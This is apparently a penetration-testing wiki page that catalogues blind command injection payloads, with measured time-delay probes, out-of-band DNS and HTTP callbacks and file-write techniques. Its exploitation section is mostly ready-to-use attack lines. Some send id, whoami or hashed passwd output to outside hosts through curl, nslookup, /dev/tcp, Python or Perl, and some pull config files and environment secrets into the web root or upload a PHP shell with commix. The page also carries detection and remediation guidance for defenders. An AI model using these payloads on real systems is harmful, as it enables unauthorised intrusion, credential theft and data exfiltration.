# Blind Command Injection Payloads

The payloads that prove — and then exploit — command execution when the response body shows you nothing: measurable delays, out-of-band DNS and HTTP callbacks, and writing output to a file you can fetch back over the web.

> [!warning] Authorized use only
> Time-based payloads tie up server worker processes and can cause a denial of service on a small target. Out-of-band payloads send your target's data to a third-party host. Both require explicit written authorisation, and the out-of-band channel in particular must be named in scope before you use it. Test only systems you own or are contracted to test.

---

## Overview

Most command injection is blind. The application shells out for a side effect — send a mail, resize an image, check a host is up, write a log line — discards stdout, and returns a fixed "Done" page whichever way the command went. Your `id` runs perfectly and you never see `uid=33`.

Three channels remain, in increasing order of reliability and decreasing order of stealth:

| Channel | Proves execution by | Works when |
|---|---|---|
| **Timing** | The response takes N seconds longer | Nothing egresses and nothing is writable. Always available. |
| **Out-of-band (DNS / HTTP)** | A request arrives at infrastructure you control | The host can reach the internet, even only via a resolver. |
| **File write** | A file you created is fetchable over HTTP | Some directory under the document root is writable. |

Timing is universal but noisy. Out-of-band is unambiguous and carries data. File write is the only one that gives you **full command output** in a blind context, and it is the fastest way to work once available.

Before assuming blindness, be sure the problem is not a filter — see [[Command-Injection-Filter-Bypass]] — and that you have the right separator for the platform, from [[Command-Injection-Separators]].

> [!warning] Replace every callback host before use
> Several payloads below call back to `135.23.158.130`, `crowdshield.com` and `xerosecurity.com` — the original list author's out-of-band test infrastructure — or to `192.0.2.151` for a listener. **These are not your hosts.** As written they send your target's data to third parties. Substitute your own collaborator domain and listener address in every one before sending anything.

---

## How It Works

### Timing: the delay must be attributable

A time-based oracle is a comparison, not an observation. One slow response proves nothing; a response that is slow *exactly when* your payload contains a delay, and fast when it does not, and slow by 15 s when you ask for 15 s, is proof.

The discipline is:

1. Baseline the endpoint — ten requests with a benign value, record the distribution, not just the mean.
2. Send the delay payload with N = 5. Confirm ≈ baseline + 5.
3. Send with N = 15. Confirm ≈ baseline + 15. **This step is what rules out coincidence** — a loaded server produces random 5-second responses, it does not produce a 15-second response precisely when you asked for 15.
4. Send with N = 0 or a benign value again and confirm the delay disappears.

Delay primitives and their real behaviour, all timed on this machine:

| Payload | Measured | Notes |
|---|---|---|
| `sleep 2` | 2.00 s | The obvious one. Blocked by name in many filters. |
| `usleep 2000000` | 2.00 s | Microseconds. Present here at `/usr/bin/usleep`. |
| `timeout 3 sleep 10` | 3.00 s | Returns after the timeout. Useful when `sleep` alone is filtered as a whole word. |
| `ping -c 3 127.0.0.1` | 2.04 s | **N packets take N-1 seconds** — the default interval is 1 s. |
| `ping -c 5 127.0.0.1` | 4.09 s | Same rule. Ask for `-c 11` to get ten seconds. |
| `ping -i 3 -c 2 127.0.0.1` | 3.04 s | `-i` is the interval between packets. |

> [!important] Two errors in almost every published `ping` payload list
> **`-n` is not the count flag on Linux.** On iputils `ping`, `-c <count>` stops after count replies and `-n` suppresses reverse DNS with no argument. `ping -n 30 127.0.0.1` on Linux does *not* wait 30 seconds. `-n` **is** the count flag on Windows `ping`, which is why cross-platform lists carry both — but only one of them delays on any given target.
> **A backgrounded delay does not delay anything.** `& ping -i 30 127.0.0.1 &` puts `ping` in the background and returns immediately; the HTTP response is not slowed at all. If you want the request to hang, do not background the delay. The trailing `&` in those payloads is there to make the *rest* of the original command still parse, so pair it with a foreground delay instead: `& ping -c 31 127.0.0.1 #`.

### Out-of-band: DNS is the channel that survives

A network egress policy that blocks outbound HTTP from the web tier almost never blocks DNS, because the host cannot function without a resolver. The resolver forwards the query, eventually reaching the authoritative nameserver for a domain **you** control, which logs it. The application never needs a route to your host — its resolver does the work.

That gives you two things:

1. **Proof of execution** — a query for a unique subdomain arrived, therefore your command ran.
2. **A data channel** — the subdomain label carries command output.

Constraints that matter when building the label (from the DNS specification, RFC 1035 §2.3.4):

- A single label is at most **63 octets**; a full name at most **255 octets**.
- Labels are case-insensitive in practice and may be case-randomised in transit by resolvers implementing DNS-0x20, so **do not use base64** — its case carries meaning. Use **base32** or hex.
- `/`, `+`, `=` and `:` are not valid in a hostname. Strip or re-encode them.

```bash
$ python3 -c "import base64;print(base64.b32encode(b'uid=33(www-data)').decode().rstrip('=').lower())"
ovuwipjtgmuho53xfvsgc5dbfe
```

That is 26 characters, comfortably inside one label. Anything longer must be split across labels or across several queries.

### File write: the only full-output channel

If any directory beneath the document root is writable by the application user — a common outcome for upload directories, cache directories and `/var/www/html` on a sloppily deployed host — redirect the command's output into it and fetch it over HTTP. You get complete, untruncated output at normal speed, which is a different class of access from extracting one bit at a time.

Two prerequisites, tested independently:

- A writable directory. `ls -ld` will not tell you blind; write a marker and try to fetch it.
- That directory is served. An upload folder outside the web root is writable but useless for this.

---

## Finding It

### Establish a baseline first

```bash
# Ten benign requests; look at the spread, not just the average.
for i in $(seq 1 10); do
  curl -sS -o /dev/null -w '%{time_total}\n' \
    --get 'http://target.lab/ping.php' --data-urlencode 'host=127.0.0.1'
done
```

### Drive the delay ladder

```bash
# 0, 5, 15, 0 — the sequence that distinguishes a real oracle from server load.
for n in 0 5 15 0; do
  printf '%2ss -> ' "$n"
  curl -sS -o /dev/null -w '%{time_total}\n' --max-time 40 \
    --get 'http://target.lab/ping.php' --data-urlencode "host=127.0.0.1;sleep ${n}"
done
```

A clean result looks like:

```text
 0s -> 0.043
 5s -> 5.051
15s -> 15.048
 0s -> 0.041
```

### Stand up an out-of-band collector

`python3` is installed here and is enough for an HTTP collector:

```bash
# Logs every callback with its full path, which is how you tell payloads apart.
sudo python3 -m http.server 80
```

```bash
# Slightly better: log the Host header and full request line to a file.
sudo python3 -c "
import http.server, datetime
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        print(datetime.datetime.now().isoformat(), self.client_address[0], self.path, dict(self.headers), flush=True)
        self.send_response(200); self.end_headers(); self.wfile.write(b'ok')
    log_message = lambda *a, **k: None
http.server.HTTPServer(('0.0.0.0', 80), H).serve_forever()
"
```

For DNS you need a domain whose NS records point at a host you control, then something to log queries. If you only need proof and not data, a public OAST service (PortSwigger Collaborator, `interact.sh`) does the same job — but check that sending target-derived data to a third party is inside scope first.

> [!note]
> Burp Suite and its Collaborator are **not installed on this machine**. The equivalents used here are a self-hosted HTTP listener as above, `mitmproxy` for request capture and replay, and `commix` v4.1 for automated blind testing. Where a lab or a write-up says "use Collaborator", substitute your own domain or an `interact.sh` client.

---

## Exploitation

### Time-based probes — `sleep`

The full ladder. Run each at two different values before believing any of them.

```bash
| sleep 1
; sleep 1
& sleep 1
&& sleep 1
sleep 1
|| sleep 10
| sleep 10
; sleep 10
& sleep 10
&& sleep 10
sleep 10
|| sleep 15
| sleep 15
; sleep 15
& sleep 15
&& sleep 15
| sleep 5
; sleep 5
& sleep 5
&& sleep 5
sleep 5
```

When the literal word `sleep` is filtered, both substitutes are present on this machine and produce the same measurable delay:

```bash
; usleep 5000000
; timeout 5 sleep 10
; timeout 5 tail -f /dev/null
```

`commix` automates the swap with its `sleep2usleep.py` and `sleep2timeout.py` tampers — see [[Command-Injection-Filter-Bypass]] for the full tamper table.

### Time-based probes — `ping`

For hosts where `sleep` is unavailable or filtered. Note the flag difference: `-i` sets the interval on Linux `ping`, `-n` sets the count on Windows `ping` — the two forms cover both platforms.

```bash
& ping -i 30 127.0.0.1 &
& ping -n 30 127.0.0.1 &
%0a ping -i 30 127.0.0.1 %0a
`ping 127.0.0.1`
& ping -i 30 127.0.0.1 &
& ping -n 30 127.0.0.1 &
`ping 127.0.0.1`
```

Corrected foreground forms that actually hold the response open, with the measured behaviour above:

```bash
; ping -c 11 127.0.0.1        # Linux: ~10 s
& ping -n 11 127.0.0.1        # Windows: ~10 s
; ping -i 5 -c 2 127.0.0.1    # Linux: ~5 s
%0a ping -c 16 127.0.0.1 %0a  # Linux: ~15 s
```

A cross-platform polyglot that tries both `ping` forms and both quoting styles in a single request:

```bash
%2 -n 21 127.0.0.1||`ping -c 21 127.0.0.1` #' |ping -n 21 127.0.0.1||`ping -c 21 127.0.0.1` #\" |ping -n 21 127.0.0.1
```

### Time-based probes — code-level sinks

When the sink is `eval()` rather than `system()`, the delay is a language function, not a command. These are PHP:

```php
%20{${sleep(20)}}
%20{${sleep(3)}}
{${sleep(10)}}
 {${sleep(20)}}
{${sleep(20)}}
 {${sleep(3)}}
{${sleep(3)}}
 {${sleep(hexdec(dechex(20)))}}
{${sleep(hexdec(dechex(20)))}}
```

The `hexdec(dechex(20))` form is filter evasion: it evaluates to `20` without the literal digits appearing next to `sleep`. See [[PHP-Code-Injection]] for the sink analysis, and [[Python-Code-Injection]] and [[Server-Side-JavaScript-Injection]] for the equivalents in those runtimes.

### A complete timing exchange

```http
GET /subscribe.php?email=a%40b.test HTTP/1.1
Host: target.lab
Accept: */*
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 34
X-Response-Time: 41ms

<p>Thanks, you are subscribed.</p>
```

```http
GET /subscribe.php?email=a%40b.test%3Bsleep%2015 HTTP/1.1
Host: target.lab
Accept: */*
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 34
X-Response-Time: 15048ms

<p>Thanks, you are subscribed.</p>
```

The body is byte-identical. `X-Response-Time` and `Content-Length` together are the whole finding: same output, fifteen extra seconds, exactly as requested.

### Out-of-band callbacks — HTTP

Timing is noisy on a loaded server. A DNS or HTTP hit on infrastructure you control is unambiguous, and the callback can carry command output in the URL.

```bash
| curl http://crowdshield.com/.testing/rce.txt
& curl http://crowdshield.com/.testing/rce.txt
; curl https://crowdshield.com/.testing/rce_vuln.txt
&& curl https://crowdshield.com/.testing/rce_vuln.txt
curl https://crowdshield.com/.testing/rce_vuln.txt
$(`curl https://crowdshield.com/.testing/rce_vuln.txt?req=22jjffjbn`)
| wget http://crowdshield.com/.testing/rce.txt
& wget http://crowdshield.com/.testing/rce.txt
; wget https://crowdshield.com/.testing/rce_vuln.txt
$(`wget https://crowdshield.com/.testing/rce_vuln.txt`)
&& wget https://crowdshield.com/.testing/rce_vuln.txt
wget https://crowdshield.com/.testing/rce_vuln.txt
$(`wget https://crowdshield.com/.testing/rce_vuln.txt?req=22jjffjbn`)
```

Polyglot forms that try several separators and both fetchers in one request:

```bash
 curl https://crowdshield.com/.testing/rce_vuln.txt ||`curl https://crowdshield.com/.testing/rce_vuln.txt` #' |curl https://crowdshield.com/.testing/rce_vuln.txt||`curl https://crowdshield.com/.testing/rce_vuln.txt` #\" |curl https://crowdshield.com/.testing/rce_vuln.txt
curl https://crowdshield.com/.testing/rce_vuln.txt ||`curl https://crowdshield.com/.testing/rce_vuln.txt` #' |curl https://crowdshield.com/.testing/rce_vuln.txt||`curl https://crowdshield.com/.testing/rce_vuln.txt` #\" |curl https://crowdshield.com/.testing/rce_vuln.txt
```

Stand up a collector and substitute your own host:

```bash
# Log every callback, including the path used to identify which payload fired.
python3 -m http.server 80
```

```bash
# Exfiltrate command output in the path of the callback URL.
curl "http://YOUR-HOST/$(id | base64 -w0)"
```

Give every payload a unique marker so you can tell which injection point fired:

```bash
; curl http://YOUR-HOST/p01-semicolon
| curl http://YOUR-HOST/p02-pipe
& curl http://YOUR-HOST/p03-amp
&& curl http://YOUR-HOST/p04-andand
`curl http://YOUR-HOST/p05-backtick`
$(curl http://YOUR-HOST/p06-dollarparen)
%0acurl%20http://YOUR-HOST/p07-newline%0a
```

When `curl` and `wget` are both absent — which a hardened container makes likely — the shell itself can open a socket in bash, and other interpreters usually present will do the same:

```bash
; exec 3<>/dev/tcp/YOUR-HOST/80; printf 'GET /bashtcp HTTP/1.0\r\n\r\n' >&3
; python3 -c "import urllib.request;urllib.request.urlopen('http://YOUR-HOST/py')"
; perl -MIO::Socket::INET -e '$s=IO::Socket::INET->new("YOUR-HOST:80");print $s "GET /perl HTTP/1.0\r\n\r\n"'
```

### Out-of-band callbacks — DNS

The most reliable channel there is, because egress filtering almost never covers it.

```bash
; nslookup p01.yourdomain.tld
; dig +short p02.yourdomain.tld
; host p03.yourdomain.tld
; ping -c 1 p04.yourdomain.tld
; curl http://p05.yourdomain.tld/     # the DNS lookup happens even if HTTP is blocked
```

Carrying data — base32, lowercased, so DNS case-randomisation cannot corrupt it:

```bash
; nslookup $(whoami).yourdomain.tld
; nslookup $(id | base32 -w0 | tr -d '=' | tr 'A-Z' 'a-z').yourdomain.tld
; nslookup $(hostname).$(id -u).yourdomain.tld
; nslookup $(cat /etc/passwd | md5sum | cut -c1-32).yourdomain.tld
```

Windows equivalents:

```bat
& nslookup %USERNAME%.yourdomain.tld
& nslookup %COMPUTERNAME%.yourdomain.tld
& powershell -c "Resolve-DnsName ((whoami) -replace '\\','-').yourdomain.tld"
```

> [!tip]
> When HTTP egress is blocked, DNS usually is not. `nslookup $(whoami).yourdomain.tld` puts the output in a DNS query that your authoritative nameserver logs — the most reliable OOB channel there is. Because a resolver caches, use a **fresh unique label on every attempt**; a repeated query for the same name may never leave the target's network.

### File-write confirmation — full output with no channel at all

The technique that turns a blind finding into ordinary in-band exploitation. Write output into a directory that is both writable and served, then fetch it.

Step 1 — write a marker with a name nobody will guess:

```bash
; id > /var/www/html/9f2c1a.txt
; whoami > /var/www/html/9f2c1a.txt
; id > ./9f2c1a.txt
; id > uploads/9f2c1a.txt
; id > /var/www/html/uploads/9f2c1a.txt
```

Step 2 — fetch it:

```http
GET /9f2c1a.txt HTTP/1.1
Host: target.lab
```

```http
HTTP/1.1 200 OK
Content-Type: text/plain
Content-Length: 54

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Step 3 — once it works, run anything:

```bash
; (id; uname -a; pwd; ls -la; cat /etc/passwd) > /var/www/html/9f2c1a.txt 2>&1
; env > /var/www/html/9f2c1a.txt
; cat /var/www/html/config.php > /var/www/html/9f2c1a.txt
; find / -name '*.env' -readable 2>/dev/null > /var/www/html/9f2c1a.txt
```

Finding a writable, served directory when you cannot see `ls` output — write the probe and test each candidate by fetching it:

```bash
for d in / /uploads /files /tmp /assets /images /static /cache /media; do
  # inject:  ; id > <docroot>$d/9f2c1a.txt
  curl -sS -o /dev/null -w "%{http_code} $d\n" "http://target.lab${d}/9f2c1a.txt"
done
```

Redirect stderr too — `2>&1` — because a failing command's error message is often more informative than its output, and in a blind context it is the only diagnostic you get.

> [!warning]
> A file you write into the document root is attacker-reachable by anyone, not just you. Use an unguessable name, record the exact path in your notes at the moment you create it, and delete it during cleanup. The same discipline applies with far more force to a webshell — see [[Command-Injection-Payload]].

Windows equivalents:

```bat
& whoami > C:\inetpub\wwwroot\9f2c1a.txt
& systeminfo > C:\inetpub\wwwroot\9f2c1a.txt
& dir C:\inetpub\wwwroot > C:\inetpub\wwwroot\9f2c1a.txt
& powershell -c "Get-ChildItem C:\ | Out-File C:\inetpub\wwwroot\9f2c1a.txt"
```

### Automating with `commix`

`commix` v4.1 is installed here and implements all three channels. Flags below are from this machine's `commix -h`:

```bash
# Time-based, with an explicit delay and no interactive prompts.
commix -u 'http://target.lab/subscribe.php?email=a@b.test' -p email \
       --technique=t --time-sec=10 --batch
```

```bash
# Replay a captured request and force a single command through the blind channel.
commix -r subscribe.req --level=3 --os-cmd='id' --batch
```

```bash
# File-based (semi-blind) technique: commix writes output into the web root
# and fetches it back — the automated form of the manual channel above.
commix -r subscribe.req --technique=f --tmp-path='/var/www/html/' --batch
```

```bash
# File access primitives, which use the same channel.
commix -r subscribe.req --file-read='/etc/passwd'
commix -r subscribe.req --file-write='shell.php' --file-dest='/var/www/html/9f2c1a.php'
```

| Flag | Purpose |
|---|---|
| `--technique=TECH` | Restrict to a technique. This build accepts `c`, `e`, `t`, `f` (`AVAILABLE_TECHNIQUES` in `src/utils/settings.py`) — classic, eval-based, **time-based**, **file-based**. The last two are the blind ones. |
| `--tmp-path=TMP_PATH` | Absolute path of the web server's temp directory, used by the file-based technique. |
| `--time-sec=TIMESEC` | Seconds to delay the OS response. |
| `--os-cmd=OS_CMD` | Execute a single operating system command. |
| `--os=OS` | Force back-end operating system (`Windows` or `Unix`). |
| `--file-read` / `--file-write` / `--file-upload` | File access on the target host. |
| `--tamper=TAMPER` | Apply tamper scripts — see [[Command-Injection-Filter-Bypass]]. |
| `--batch` | Never ask for user input; use the default behaviour. |
| `--skip-waf` | Skip heuristic detection of WAF/IPS protection. |

---

## Impact

| Aspect | Detail |
|---|---|
| Severity relative to in-band | **Identical.** Blindness is a property of the response, not of the flaw. The attacker still runs arbitrary commands as the application user. |
| Time to full compromise | Minutes once a channel is established — the file-write channel gives complete output immediately. |
| Confidentiality | Full read of everything the app user can read, exfiltrated via DNS, HTTP or a fetchable file. |
| Integrity | Arbitrary writes, including a webshell in the document root, which removes the blindness permanently. |
| Availability | A long `sleep` in every request exhausts the worker pool; PHP-FPM and most WSGI/Rack servers have a small fixed number of children. |
| Data exfiltration ceiling | DNS: ~63 usable octets per label, ~250 per query. HTTP: unlimited. File write: unlimited. |
| Why it is often missed | Automated scanners that only diff response bodies report nothing. This class is found by measuring time and by watching an out-of-band listener. |
| CWE | [CWE-78](https://cwe.mitre.org/data/definitions/78.html); the timing oracle aspect is [CWE-208](https://cwe.mitre.org/data/definitions/208.html). |
| Severity | Critical. |

---

## Detection

- **Response-time outliers clustered by parameter.** A route with a p99 of 200 ms occasionally taking 5, 10 or 15 seconds is the entire time-based methodology. Record per-request duration alongside the parameter values; the delay ladder (0/5/15/0) is unmistakable once you group by source and endpoint. Alert on *repeated* outliers from one source, not on a single slow request.
- **Round-number delays.** Genuine slowness is distributed; injected delays cluster at exactly 5, 10, 15 and 30 seconds. That distributional signature is easier to alert on than any request signature.
- **Outbound DNS from the application tier to a domain never seen before.** The web tier should resolve a short, stable set of names. Log all queries at the resolver, baseline them, and alert on first-seen apex domains — this catches every DNS payload above regardless of encoding.
- **Long, high-entropy, single-use subdomain labels.** A 26-to-63-character base32 or hex label under an unfamiliar domain is exfiltration, not browsing. Alert on label length plus entropy.
- **Any outbound HTTP from a host that should only talk to its database and cache.** Default-deny egress converts the entire out-of-band section into a firewall log entry.
- **`curl`, `wget`, `nslookup`, `dig`, `host`, `ping`, `sleep`, `usleep`, `timeout`, `base32`, `base64` executed by a web-server process.** Process-tree telemetry (auditd `execve`, Sysmon Event ID 1, EDR) catches these with near-zero false positives, and it is the one control that is unaffected by payload encoding.
- **Bash's `/dev/tcp` pseudo-device in a command line**, which is the egress path used when `curl` and `wget` have been removed from the image.
- **New files in the document root.** File-integrity monitoring on the web root catches the file-write channel. A `.txt` or `.php` file that no deployment produced is a confirmed compromise, not an alert to triage.
- **404s for a randomly-named file immediately preceding a 200 for the same name.** That sequence — probe, inject, fetch — is the file-write channel being established, and it is visible in ordinary access logs.
- **Shell redirection operators in request parameters.** `>`, `>>`, `2>&1` in a field that should be an e-mail address or an ID.

---

## Remediation

1. **Do not invoke a shell.** As with every command injection, the fix is upstream of the channel. Use a language API; where you must run a program, pass arguments as an array to an `execve`-family call with `shell=False`. No shell means no delay, no callback and no redirect.
2. **Default-deny egress from the application tier.** This single control neutralises the entire out-of-band section. Allow only the specific destinations the application genuinely needs.
3. **Force DNS through a controlled resolver and log every query.** Blocking arbitrary outbound port 53 while running a local forwarder gives you both the block and the visibility, and DNS exfiltration becomes a log entry instead of a silent success.
4. **Make the document root read-only to the application user.** Serve static assets from a separate volume, keep upload directories outside the web root, and configure the server never to execute anything in an upload path. This removes the file-write channel and the webshell escalation together.
5. **Set aggressive, enforced timeouts on any subprocess.** A hard limit — `subprocess.run(..., timeout=5)`, `set_time_limit()`, an FPM `request_terminate_timeout` — turns a 30-second `sleep` payload into a 5-second failure and removes both the oracle's resolution and the denial-of-service leverage.
6. **Cap concurrency per client.** Time-based exploitation needs many slow requests; rate limiting per source makes bit-by-bit extraction impractical even where the oracle exists. See [[Rate-limiting]].
7. **Normalise error and timing behaviour.** Return the same generic response and, where feasible, a floor response time, so a successful command is not distinguishable from a failed one.
8. **Patch and inventory anything reachable that shells out**, including CGI, appliance web interfaces and internal admin tools — the places blind command injection survives longest precisely because nobody sees the output.
9. **Instrument the process tree.** Detection item 6 is the control that works after prevention has failed and is unaffected by every evasion in [[Command-Injection-Filter-Bypass]].

---

## References

- PortSwigger Web Security Academy — Blind OS command injection — <https://portswigger.net/web-security/os-command-injection#blind-os-command-injection-vulnerabilities>
- OWASP Web Security Testing Guide — Testing for Command Injection (WSTG-INPV-12) — <https://owasp.org/www-project-web-security-testing-guide/>
- OWASP OS Command Injection Defense Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html>
- RFC 1035 — Domain Names, Implementation and Specification (IETF); label and name size limits in §2.3.4 — <https://www.rfc-editor.org/rfc/rfc1035>
- RFC 4648 — The Base16, Base32, and Base64 Data Encodings (IETF) — <https://www.rfc-editor.org/rfc/rfc4648>
- iputils `ping(8)` — `-c` count and `-i` interval semantics — <https://manpages.debian.org/unstable/iputils-ping/ping.8.en.html>
- Microsoft Learn — `ping` command reference, `-n <count>` on Windows — <https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ping>
- commix project — <https://github.com/commixproject/commix>
- CWE-78 — <https://cwe.mitre.org/data/definitions/78.html>
- CWE-208 — Observable Timing Discrepancy — <https://cwe.mitre.org/data/definitions/208.html>

---

## Related
- [[Blind-OS-Command-Injection-Example]] — the worked lab walkthrough these payloads are written for.
- [[Command-Injection-Separators]] — choosing the separator before you can measure anything.
- [[Command-Injection-Filter-Bypass]] — what to do when `sleep`, `curl` or `nslookup` is the blocked word.
- [[Command-Injection-Payload]] — the payload hub, and the enumeration and shell payloads to run once a channel exists.
- [[OS-Command-Injection]] — the vulnerability, its sinks, and the code-level fixes.
- [[Time-based-Blind-SQL-Injection]] — the same timing-oracle discipline against a SQL interpreter.
- [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] — the same DNS and HTTP channels from a database engine.
- [[Rate-limiting]] — the control that makes blind extraction impractically slow.
